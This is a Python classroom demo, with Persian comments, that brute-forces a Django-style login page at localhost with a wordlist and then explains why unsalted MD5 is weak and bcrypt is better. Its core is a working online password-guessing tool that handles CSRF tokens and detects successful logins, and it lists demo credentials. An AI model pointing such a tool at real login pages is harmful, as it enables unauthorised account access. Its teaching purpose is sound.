#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🎯 نمایش زنده کراک MD5 - نسخه کلاس درس
حمله Dictionary Attack با نمایش بصری جذاب
"""

import hashlib
import time
import requests
from colorama import init, Fore, Back, Style
import sys
import os

init(autoreset=True)

class LiveCracker:
    def __init__(self, target_url, username, wordlist_file):
        self.target_url = target_url
        self.username = username
        self.wordlist_file = wordlist_file
        self.passwords = []
        self.attempts = 0
        self.start_time = None
        
    def load_wordlist(self):
        """Loading wordlist"""
        print(f"{Fore.CYAN}╔{'═'*78}╗")
        print(f"{Fore.CYAN}║ {Fore.WHITE}Loading Dictionary...{' '*55}║")
        print(f"{Fore.CYAN}╚{'═'*78}╝")
        
        try:
            with open(self.wordlist_file, 'r', encoding='utf-8') as f:
                self.passwords = [line.strip() for line in f if line.strip()]
            
            print(f"{Fore.GREEN}✓ {len(self.passwords)} passwords loaded\n")
            return True
        except FileNotFoundError:
            print(f"{Fore.RED}✗ Wordlist file not found: {self.wordlist_file}")
            return False
    
    def try_login(self, password):
        """تلاش برای ورود"""
        self.attempts += 1
        
        try:
            session = requests.Session()
            
            # GET برای CSRF token
            response = session.get(self.target_url, timeout=5)
            csrf_token = session.cookies.get('csrftoken', '')
            
            # اگر CSRF token نبود، از HTML استخراج کن
            if not csrf_token:
                import re
                match = re.search(r'csrfmiddlewaretoken["\']?\s*value=["\'](.*?)["\']', response.text)
                if match:
                    csrf_token = match.group(1)
            
            data = {
                'username': self.username,
                'password': password,
            }
            
            if csrf_token:
                data['csrfmiddlewaretoken'] = csrf_token
            
            headers = {
                'Referer': self.target_url,
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
                'X-CSRFToken': csrf_token if csrf_token else ''
            }
            
            response = session.post(self.target_url, data=data, headers=headers, 
                                  allow_redirects=False, timeout=5)
            
            # بررسی موفقیت
            if response.status_code == 302:
                location = response.headers.get('Location', '')
                if 'dashboard' in location.lower():
                    return True
            
            # چک محتوا برای موفقیت
            if response.status_code == 200:
                if 'خوش آمدید' in response.text or 'داشبورد' in response.text:
                    return True
            
            return False
            
        except Exception as e:
            return False
    
    def show_attempt(self, password, index):
        """Display current attempt"""
        password_hash = hashlib.md5(password.encode()).hexdigest()
        
        # Calculate progress
        progress = (index / len(self.passwords)) * 100
        bar_length = 50
        filled = int((progress / 100) * bar_length)
        bar = '█' * filled + '░' * (bar_length - filled)
        
        # Clear previous line
        print(f"\r{' '*100}", end='')
        
        # Display information
        print(f"\r{Fore.YELLOW}[Attempt {self.attempts:03d}] "
              f"{Fore.CYAN}[{bar}] {progress:5.1f}% "
              f"{Fore.WHITE}│ Password: {Fore.YELLOW}{password:20s} "
              f"{Fore.WHITE}│ Hash: {Fore.RED}{password_hash[:20]}... "
              f"{Fore.RED}✗", end='', flush=True)
    
    def show_success(self, password):
        """Display success message"""
        print(f"\r{' '*100}")  # Clear line
        print()
        
        # Success banner
        print(f"{Fore.GREEN}{'█'*80}")
        print(f"{Back.GREEN}{Fore.BLACK}{' '*25}🎯 PASSWORD CRACKED! 🎯{' '*25}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}{'█'*80}\n")
        
        # Cracked credentials
        password_hash = hashlib.md5(password.encode()).hexdigest()
        
        print(f"{Fore.WHITE}╔{'═'*78}╗")
        print(f"{Fore.WHITE}║ {Fore.YELLOW}👤 Username : {Fore.WHITE}{self.username:60s}║")
        print(f"{Fore.WHITE}║ {Fore.YELLOW}🔑 Password : {Fore.GREEN}{Style.BRIGHT}{password:60s}{Style.RESET_ALL}║")
        print(f"{Fore.WHITE}╠{'═'*78}╣")
        print(f"{Fore.WHITE}║ {Fore.RED}MD5 Hash   : {password_hash:60s}║")
        print(f"{Fore.WHITE}╚{'═'*78}╝\n")
    
    def show_stats(self, elapsed_time):
        """Display attack statistics"""
        speed = self.attempts / elapsed_time if elapsed_time > 0 else 0
        
        print(f"{Fore.CYAN}╔{'═'*78}╗")
        print(f"{Fore.CYAN}║ {Fore.WHITE}{Style.BRIGHT}Attack Statistics:{' '*61}║")
        print(f"{Fore.CYAN}╠{'═'*78}╣")
        print(f"{Fore.CYAN}║ {Fore.WHITE}Total Attempts   : {Fore.YELLOW}{self.attempts:,} attempts{' '*42}║")
        print(f"{Fore.CYAN}║ {Fore.WHITE}Time Elapsed     : {Fore.YELLOW}{elapsed_time:.3f} seconds{' '*41}║")
        print(f"{Fore.CYAN}║ {Fore.WHITE}Attack Speed     : {Fore.YELLOW}{speed:.2f} attempts/sec{' '*38}║")
        print(f"{Fore.CYAN}╚{'═'*78}╝\n")
    
    def attack(self):
        """Start the attack"""
        # Clear screen
        os.system('cls' if os.name == 'nt' else 'clear')
        
        # Main header
        print(f"\n{Fore.RED}{Style.BRIGHT}")
        print("╔═══════════════════════════════════════════════════════════════════════════════╗")
        print("║                                                                               ║")
        print("║   ███╗   ███╗██████╗ ███████╗    ██████╗ ██████╗ ██╗   ██╗████████╗███████╗  ║")
        print("║   ████╗ ████║██╔══██╗██╔════╝    ██╔══██╗██╔══██╗██║   ██║╚══██╔══╝██╔════╝  ║")
        print("║   ██╔████╔██║██║  ██║███████╗    ██████╔╝██████╔╝██║   ██║   ██║   █████╗    ║")
        print("║   ██║╚██╔╝██║██║  ██║╚════██║    ██╔══██╗██╔══██╗██║   ██║   ██║   ██╔══╝    ║")
        print("║   ██║ ╚═╝ ██║██████╔╝███████║    ██████╔╝██║  ██║╚██████╔╝   ██║   ███████╗  ║")
        print("║   ╚═╝     ╚═╝╚═════╝ ╚══════╝    ╚═════╝ ╚═╝  ╚═╝ ╚═════╝    ╚═╝   ╚══════╝  ║")
        print("║                                                                               ║")
        print("║              🎯 DICTIONARY ATTACK - Live MD5 Cracking Demo 🎯                 ║")
        print("║                                                                               ║")
        print("╚═══════════════════════════════════════════════════════════════════════════════╝")
        print(Style.RESET_ALL)
        
        # Target information
        print(f"\n{Fore.WHITE}╔{'═'*78}╗")
        print(f"{Fore.WHITE}║ {Fore.YELLOW}🎯 Target         : {Fore.WHITE}{self.target_url:55s}║")
        print(f"{Fore.WHITE}║ {Fore.YELLOW}👤 Username       : {Fore.WHITE}{self.username:55s}║")
        print(f"{Fore.WHITE}║ {Fore.YELLOW}⚔️  Attack Type    : {Fore.WHITE}Dictionary Attack{' '*39}║")
        print(f"{Fore.WHITE}║ {Fore.RED}🐛 Vulnerability  : {Fore.RED}MD5 Hash without Salt{' '*34}║")
        print(f"{Fore.WHITE}╚{'═'*78}╝\n")
        
        if not self.load_wordlist():
            return False
        
        # Countdown
        print(f"{Fore.CYAN}[*] Starting attack in:")
        for i in range(3, 0, -1):
            print(f"{Fore.YELLOW}    [{i}]", end=" ", flush=True)
            time.sleep(0.5)
        print(f"{Fore.GREEN}[GO!]\n")
        
        self.start_time = time.time()
        found = False
        found_password = None
        
        # Attack loop
        for i, password in enumerate(self.passwords, 1):
            self.show_attempt(password, i)
            
            if self.try_login(password):
                found = True
                found_password = password
                break
            
            # Delay for visualization
            time.sleep(0.02)
        
        elapsed_time = time.time() - self.start_time
        
        print()  # New line
        
        if found:
            self.show_success(found_password)
            self.show_stats(elapsed_time)
            
            # Security analysis
            print(f"{Fore.RED}╔{'═'*78}╗")
            print(f"{Fore.RED}║ {Fore.WHITE}{Style.BRIGHT}⚠️  Why is MD5 Dangerous?{' '*52}║")
            print(f"{Fore.RED}╠{'═'*78}╣")
            print(f"{Fore.RED}║ {Fore.WHITE}❌ Too Fast       : MD5 is very fast (good for files, bad for passwords!)    ║")
            print(f"{Fore.RED}║ {Fore.WHITE}❌ No Salt        : Same passwords produce identical hashes                   ║")
            print(f"{Fore.RED}║ {Fore.WHITE}❌ Rainbow Tables : Pre-computed tables enable instant cracking               ║")
            print(f"{Fore.RED}║ {Fore.WHITE}❌ GPU Friendly   : GPUs can generate billions of hashes per second           ║")
            print(f"{Fore.RED}╚{'═'*78}╝\n")
            
            print(f"{Fore.GREEN}╔{'═'*78}╗")
            print(f"{Fore.GREEN}║ {Fore.WHITE}{Style.BRIGHT}✅ Solution: Use bcrypt{' '*54}║")
            print(f"{Fore.GREEN}╠{'═'*78}╣")
            print(f"{Fore.GREEN}║ {Fore.WHITE}✓ Intentionally Slow : ~0.3 sec per hash (30,000x slower than MD5!)       ║")
            print(f"{Fore.GREEN}║ {Fore.WHITE}✓ Automatic Salt     : Each password gets a unique salt                    ║")
            print(f"{Fore.GREEN}║ {Fore.WHITE}✓ Cost Factor        : Configurable for future-proofing (12 = 4096 rounds) ║")
            print(f"{Fore.GREEN}║ {Fore.WHITE}✓ GPU Resistant      : Designed to resist GPU attacks                      ║")
            print(f"{Fore.GREEN}╚{'═'*78}╝\n")
            
            print(f"{Fore.YELLOW}[💡] With bcrypt, cracking this password would take {Fore.RED}{Style.BRIGHT}YEARS{Style.RESET_ALL}{Fore.YELLOW}!")
            print(f"{Fore.CYAN}[🎓] Lesson: Always use bcrypt for password hashing!\n")
            
            return True
        else:
            print(f"\n{Fore.RED}╔{'═'*78}╗")
            print(f"{Fore.RED}║ {Fore.WHITE}✗ Password Not Cracked{' '*55}║")
            print(f"{Fore.RED}║ {Fore.YELLOW}Password is likely not in the wordlist{' '*38}║")
            print(f"{Fore.RED}╚{'═'*78}╝\n")
            return False


def main():
    """Main function"""
    target_url = "http://127.0.0.1:8000/login/"
    
    # Select wordlist
    print(f"{Fore.CYAN}[?] Select wordlist:")
    print(f"{Fore.WHITE}    1. wordlist_demo.txt (fast - 17 words)")
    print(f"{Fore.WHITE}    2. wordlist_sample.txt (full - 810 words)")
    
    choice = input(f"\n{Fore.YELLOW}Choice (1 or 2, default: 1): ").strip()
    
    if choice == '2':
        wordlist_file = "wordlist_sample.txt"
    else:
        wordlist_file = "wordlist_demo.txt"
    
    # Select username
    print(f"\n{Fore.CYAN}[?] Available users:")
    print(f"{Fore.WHITE}    1. admin (password: admin123)")
    print(f"{Fore.WHITE}    2. test (password: password)")
    print(f"{Fore.WHITE}    3. user1 (password: 123456)")
    
    user_choice = input(f"\n{Fore.YELLOW}Choice (1, 2, 3 or direct name, default: admin): ").strip()
    
    if user_choice == '2':
        username = 'test'
    elif user_choice == '3':
        username = 'user1'
    elif user_choice and user_choice not in ['1']:
        username = user_choice
    else:
        username = 'admin'
    
    # Confirmation
    print(f"\n{Fore.RED}[!] Ready to attack:")
    print(f"{Fore.WHITE}    Target: {target_url}")
    print(f"{Fore.WHITE}    User: {username}")
    print(f"{Fore.WHITE}    Wordlist: {wordlist_file}")
    
    confirm = input(f"\n{Fore.YELLOW}[?] Start attack? (y/n): ").strip().lower()
    
    if confirm != 'y':
        print(f"{Fore.RED}[!] Attack cancelled.")
        return
    
    # Start attack
    cracker = LiveCracker(target_url, username, wordlist_file)
    cracker.attack()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Fore.RED}[!] Attack stopped by user.")
        sys.exit(0)
